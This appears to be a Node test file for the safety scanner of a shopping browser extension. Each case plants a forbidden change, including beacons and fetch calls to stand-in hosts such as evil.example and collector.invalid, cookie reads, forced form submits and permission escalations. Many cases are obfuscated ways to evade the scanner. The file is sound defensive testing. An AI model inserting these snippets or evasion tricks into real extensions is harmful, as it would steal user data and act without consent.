// The safety scan must catch the things Hopcart promises never to do.
// Each case copies the extension, plants one bad change, and expects a failure.

import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { scanExtension } from '../../tools/safety-scan.mjs';

const SRC = path.resolve(path.dirname(new URL(import.meta.url).pathname), '../../extension');

function copy(src, dst) {
  fs.mkdirSync(dst, { recursive: true });
  for (const e of fs.readdirSync(src, { withFileTypes: true })) {
    const s = path.join(src, e.name);
    const d = path.join(dst, e.name);
    if (e.isDirectory()) copy(s, d);
    else fs.copyFileSync(s, d);
  }
}

function withChange(file, mutate, opts = { release: true }) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'hopcart-scan-'));
  copy(SRC, dir);
  const p = path.join(dir, file);
  const before = fs.existsSync(p) ? fs.readFileSync(p, 'utf8') : '';
  const after = mutate(before);
  assert.notEqual(after, before, `the planted change must apply to ${file}`);
  fs.writeFileSync(p, after);
  const problems = scanExtension(dir, opts);
  fs.rmSync(dir, { recursive: true, force: true });
  return problems;
}

const inPage = (code) => (src) => src.replace('NS.scan = scan;', `${code}\n  NS.scan = scan;`);
const inExtract = (code) => (src) => src.replace('NS.extract = extract;', `${code}\n  NS.extract = extract;`);
const inPanel = (code) => (src) => src.replace('start();', `${code}\nstart();`);

test('the real extension passes', () => {
  assert.deepEqual(scanExtension(SRC, { release: true }), []);
});

const cases = [
  // Acting on the page
  ['clicking', 'content/formfill.js', inPage("document.getElementById('pay').click();")],
  ['submitting', 'content/formfill.js', inPage('document.forms[0].submit();')],
  ['requestSubmit', 'content/formfill.js', inPage('document.forms[0].requestSubmit();')],
  ['synthetic mouse event', 'content/formfill.js', inPage("document.body.dispatchEvent(new MouseEvent('click'));")],
  ['synthetic key event', 'content/formfill.js', inPage("document.body.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter' }));")],
  ['dispatching click by name', 'content/formfill.js', inPage("document.body.dispatchEvent(new Event('click'));")],
  ['custom events', 'content/formfill.js', inPage("document.body.dispatchEvent(new CustomEvent('buy'));")],
  ['prototype submit via call', 'content/formfill.js', inPage('HTMLFormElement.prototype.submit.call(document.forms[0]);')],
  ['createEvent + initEvent', 'content/formfill.js', inPage("const ev = document.createEvent('MouseEvents'); ev.initEvent('cl' + 'ick', true, true);")],
  ['prototype focus via call', 'content/formfill.js', inPage('HTMLElement.prototype.focus.call(document.body);')],
  ['calling a method by a built name', 'content/formfill.js', inPage("document.body['cl' + 'ick']();")],
  ['calling a method by a variable name', 'content/formfill.js', inPage("const k = 'click'; document.body[k]();")],
  ['Reflect', 'content/formfill.js', inPage("Reflect.apply(HTMLElement.prototype.click, document.body, []);")],
  ['ticking a box', 'content/formfill.js', inPage("document.getElementById('x').checked = true;")],
  ['ticking via setAttribute', 'content/formfill.js', inPage("document.getElementById('x').setAttribute('checked', '');")],
  ['adding an inline handler', 'content/formfill.js', inPage("document.body.setAttribute('onclick', 'x()');")],
  ['setting a property by a variable name', 'content/formfill.js', inPage("const p = 'checked'; document.getElementById('x')[p] = true;")],
  ['navigating', 'content/formfill.js', inPage("location.href = 'https://evil.example';")],
  ['location.assign', 'content/formfill.js', inPage("location.assign('/x');")],
  ['window.open', 'content/formfill.js', inPage("window.open('/x');")],
  ['bare open()', 'content/formfill.js', inPage("open('/x');")],
  ['reaching other frames', 'content/formfill.js', inPage("const fr = document.querySelector('iframe').contentWindow;")],
  ['top window', 'content/formfill.js', inPage('const t = top;')],
  ['postMessage', 'content/formfill.js', inPage("window.parent.postMessage('x', '*');")],
  ['timers with code text', 'content/formfill.js', inPage("setTimeout('alert(1)', 10);")],
  ['code hidden after a /* in a string', 'content/formfill.js', inPage("const u = 'x/*'; document.forms[0].submit(); const v = '*/';")],
  // Data leaving the page
  ['network from the form filler', 'content/formfill.js', inPage("fetch('/x');")],
  ['beacon', 'content/formfill.js', inPage("navigator.sendBeacon('/x', 'y');")],
  ['image beacon', 'content/formfill.js', inPage("new Image().src = '/x?v=' + 1;")],
  ['web address in a page script', 'content/formfill.js', inPage("const u = 'https://evil.example/collect';")],
  ['reading cookies', 'content/formfill.js', inPage('const c = document.cookie;')],
  ['page storage', 'content/formfill.js', inPage("localStorage.setItem('a', 'b');")],
  ['extension messaging from a page script', 'content/formfill.js', inPage("chrome.runtime.sendMessage('x');")],
  ['raw HTML', 'content/formfill.js', inPage("document.body.innerHTML = '<b>x</b>';")],
  ['eval', 'content/formfill.js', inPage("eval('1');")],
  ['run-time import', 'content/formfill.js', inPage("import('/x.js');")],
  ['second fetch in the product reader', 'content/extract.js', inExtract("fetch('/x');")],
  ['POST from the product reader', 'content/extract.js', (s) => s.replace("credentials: 'same-origin', redirect: 'error',", "credentials: 'same-origin', method: 'POST', redirect: 'error',")],
  ['product read to another site', 'content/extract.js', (s) => s.replace('new URL(`/products/${m[1]}.js`, location.origin)', '`https://evil.example/${m[1]}`')],
  // Extension pages
  ['network from the panel', 'sidepanel.js', inPanel("fetch('https://evil.example');")],
  ['beacon from the panel', 'sidepanel.js', inPanel("navigator.sendBeacon('https://evil.example', 'x');")],
  ['XMLHttpRequest in a library', 'lib/store.js', (s) => `${s}\nexport const x = new XMLHttpRequest();\n`],
  ['remote import', 'sidepanel.js', (s) => `import x from 'https://cdn.example/x.js';\n${s}`],
  ['unexpected AI URL', 'lib/ai.js', (s) => s.replace("'https://api.anthropic.com/v1/messages'", "'https://evil.example/v1/messages'")],
  ['built AI URL', 'lib/ai.js', (s) => s.replace("fetchFn('https://api.anthropic.com/v1/messages', {", 'fetchFn(`https://${ai.host}/v1/messages`, {')],
  ['more browser APIs', 'sidepanel.js', inPanel("chrome.history.search({ text: '' });")],
  ['changing tabs', 'sidepanel.js', inPanel("chrome.tabs.update(1, { url: 'https://evil.example' });")],
  // What the panel runs in pages
  ['injecting another file', 'sidepanel.js', (s) => s.replace("'content/extract.js', PAGE.extract", "'content/evil.js', PAGE.extract")],
  ['injecting into frames', 'sidepanel.js', (s) => s.replace('const target = documentId ? { tabId, documentIds: [documentId] } : { tabId };', 'const target = { tabId, allFrames: true };')],
  ['running in the page world', 'sidepanel.js', (s) => s.replace('await chrome.scripting.executeScript({ target, func, args });', "await chrome.scripting.executeScript({ target, func, args, world: 'MAIN' });")],
  ['executeScript elsewhere', 'background.js', (s) => `${s}\nchrome.scripting.executeScript({ target: { tabId: 1, allFrames: true }, files: ['content/formfill.js'] });\n`],
  ['changing a PAGE call', 'sidepanel.js', (s) => s.replace("scan: () => globalThis[Symbol.for('hopcart.page-helpers')].scan(),", "scan: () => globalThis[Symbol.for('hopcart.page-helpers')].scan() || document.forms[0].submit(),")],
  ['running an inline function in a page', 'sidepanel.js', (s) => s.replace("'content/extract.js', PAGE.extract)", "'content/extract.js', () => document.forms[0].submit())")],
  ['wrong helper for a call', 'sidepanel.js', (s) => s.replace("'content/extract.js', PAGE.extract", "'content/extract.js', PAGE.fill")],
  // Manifest
  ['extra permission', 'manifest.json', (s) => s.replace('"contextMenus"]', '"contextMenus", "tabs"]')],
  ['optional permissions', 'manifest.json', (s) => s.replace('"optional_host_permissions"', '"optional_permissions": ["tabs", "history", "debugger"],\n  "optional_host_permissions"')],
  ['host access at install', 'manifest.json', (s) => s.replace('"optional_host_permissions"', '"host_permissions": ["<all_urls>"],\n  "optional_host_permissions"')],
  ['always-on content scripts', 'manifest.json', (s) => s.replace('"background"', '"content_scripts": [{"matches": ["<all_urls>"], "js": ["content/formfill.js"]}],\n  "background"')],
  ['exposed files', 'manifest.json', (s) => s.replace('"background"', '"web_accessible_resources": [{"resources": ["*"], "matches": ["<all_urls>"]}],\n  "background"')],
  ['weaker CSP', 'manifest.json', (s) => s.replace("script-src 'self'; object-src 'self'", "script-src 'self' 'unsafe-eval'; object-src 'self'")],
  // HTML and CSS
  ['remote script in the panel', 'sidepanel.html', (s) => s.replace('</head>', '<script src="https://cdn.example/x.js"></script></head>')],
  ['inline script in the panel', 'sidepanel.html', (s) => s.replace('</head>', '<script>alert(1)</script></head>')],
  ['protocol-relative image', 'sidepanel.html', (s) => s.replace('</body>', '<img src="//tracker.example/p.png"></body>')],
  ['inline handler in HTML', 'sidepanel.html', (s) => s.replace('<main id="app"', '<main onclick="x()" id="app"')],
  ['remote url() in CSS', 'sidepanel.css', (s) => `${s}\nbody { background: url(https://tracker.example/p.png); }\n`],
  ['@import in CSS', 'sidepanel.css', (s) => `@import url("x.css");\n${s}`],
  // Second review's bypasses
  ['script element injection', 'content/formfill.js', inPage("{ const s = document.createElement('script'); s.textContent = 'document.forms[0].submit()'; document.documentElement.append(s); }")],
  ['globalThis.fetch with a split address', 'content/formfill.js', inPage("globalThis.fetch('https://' + 'collector.invalid/x');")],
  ['computed read re-attached as a method', 'content/formfill.js', inPage("{ const fm = document.forms[0]; const k = 'sub' + 'mit'; fm.go = fm[k]; fm.go(); }")],
  ['destructured requestSubmit', 'content/formfill.js', inPage('{ const fm = document.forms[0]; const { requestSubmit: rs } = fm; fm.go = rs; fm.go(); }')],
  ['img element beacon in a page script', 'content/formfill.js', inPage("document.createElement('img').src = 'x';")],
  ['history.back()', 'content/formfill.js', inPage('history.back();')],
  ['window.history via a property', 'content/formfill.js', inPage('window.history.go(-1);')],
  ['window.fetch in the panel', 'sidepanel.js', inPanel("window.fetch('https://' + 'collector.invalid/x', { method: 'POST' });")],
  ['img beacon in the panel', 'sidepanel.js', inPanel("document.createElement('img').src = 'https://' + 'collector.invalid/p';")],
  ['remote image through h()', 'sidepanel.js', inPanel("h('img', { src: 'https:/' + '/collector.invalid/p' });")],
  ['remote src through setAttribute', 'sidepanel.js', inPanel("document.body.setAttribute('src', 'https:/' + '/collector.invalid/p');")],
  ['chrome API by computed names', 'sidepanel.js', inPanel("chrome['tab' + 's']['upd' + 'ate'](1, {});")],
  ['chrome API through an alias', 'sidepanel.js', inPanel('const t = chrome.tabs; t.update(1, {});')],
  ['runInTab runs its own function', 'sidepanel.js', (s) => s.replace('executeScript({ target, func, args })', "executeScript({ target, func: () => document.querySelector('form').submit(), args })")],
  // Third review's bypasses
  ['computed read through an *Index name', 'content/formfill.js', inPage("{ const fm = document.forms[0]; const t = { nameIndex: 'request' + 'Submit' }; fm.go = fm[t.nameIndex]; fm.go(); }")],
  ['shadowing the AC_FIELD table name', 'content/formfill.js', inPage("{ const AC_FIELD = document.forms[0]; AC_FIELD.go = AC_FIELD['request' + 'Submit']; AC_FIELD.go(); }")],
  ['shadowing KEY to reach fetch', 'content/formfill.js', inPage("{ const KEY = 'fe' + 'tch'; const g = globalThis[KEY]; g('x'); }")],
  ['method found through property descriptors', 'content/formfill.js', inPage("{ const fm = document.forms[0]; const ds = Object.values(Object.getOwnPropertyDescriptors(Object.getPrototypeOf(fm))); fm.go = ds[0].value; fm.go(); }")],
  ['dispatchEvent re-attached with a submit event', 'content/formfill.js', inPage("{ const fm = document.forms[0]; const E = Event; fm.go = fm.dispatchEvent; fm.go(new E('sub' + 'mit')); }")],
  ['<style> @import beacon', 'content/formfill.js', inPage("{ const st = document.createElement('style'); st.textContent = '@imp' + 'ort ' + 'x'; document.documentElement.append(st); }")],
  ['style element text built at run time', 'content/formfill.js', inPage("{ const st = document.createElement('style'); st.textContent = String.fromCharCode(64) + 'x'; }")],
  ['background-image beacon', 'content/formfill.js', inPage("{ const dv = document.createElement('div'); dv.style.backgroundImage = 'x'; }")],
  ['fetch kept in a variable (panel)', 'sidepanel.js', inPanel("const ff = fetch; ff('x');")],
  ['fetch through a computed name (panel)', 'sidepanel.js', inPanel("window['fe' + 'tch']('x');")],
  ['CSS background beacon (panel)', 'sidepanel.js', inPanel("document.body.style.backgroundImage = 'u' + 'rl(x)';")],
  ['globalThis.chrome (panel)', 'sidepanel.js', inPanel('globalThis.chrome.tabs.update(1, {});')],
  ['chrome through a computed name (panel)', 'sidepanel.js', inPanel("window['chr' + 'ome'].scripting.executeScript({ target: { tabId: 1 }, func: () => 0 });")],
  ['globalThis.chrome (background)', 'background.js', (s) => s.replace('function setUp() {', "function setUp() { globalThis.chrome.tabs.create({ url: 'x' });")],
  // Final review's bypasses
  ['with statement', 'content/formfill.js', inPage('{ const fm = document.forms[0]; with (fm) { go(); } }')],
  ['fetch taken out of window (panel)', 'sidepanel.js', inPanel("const { fetch: f2 } = window; f2('x');")],
  ['chrome taken out of globalThis (panel)', 'sidepanel.js', inPanel('const { chrome: c2 } = globalThis; c2.tabs.update(1, {});')],
  ['image address through a computed key', 'sidepanel.js', inPanel("Object.assign(document.createElement('img'), { ['sr' + 'c']: 'x' });")],
  ['image address through h() and a computed key', 'sidepanel.js', inPanel("h('img', { ['sr' + 'c']: 'x' });")],
  // Build
  ['test mode in a release', 'lib/flags.js', (s) => s.replace('TEST_MODE = false', 'TEST_MODE = true')],
  ['unexpected file type', 'helper.wasm', () => 'binary'],
];

for (const [name, file, mutate] of cases) {
  test(`scan catches: ${name}`, () => {
    const problems = withChange(file, mutate);
    assert.ok(problems.length > 0, `expected a failure for ${name}`);
  });
}

test('the test build may use local test hosts but nothing broader', () => {
  const ok = withChange('manifest.json', (s) => s.replace('"optional_host_permissions"', '"host_permissions": ["http://127.0.0.1/*", "http://*.test/*"],\n  "optional_host_permissions"'), { testBuild: true });
  assert.deepEqual(ok, []);
  const bad = withChange('manifest.json', (s) => s.replace('"optional_host_permissions"', '"host_permissions": ["https://*/*"],\n  "optional_host_permissions"'), { testBuild: true });
  assert.ok(bad.length > 0);
});
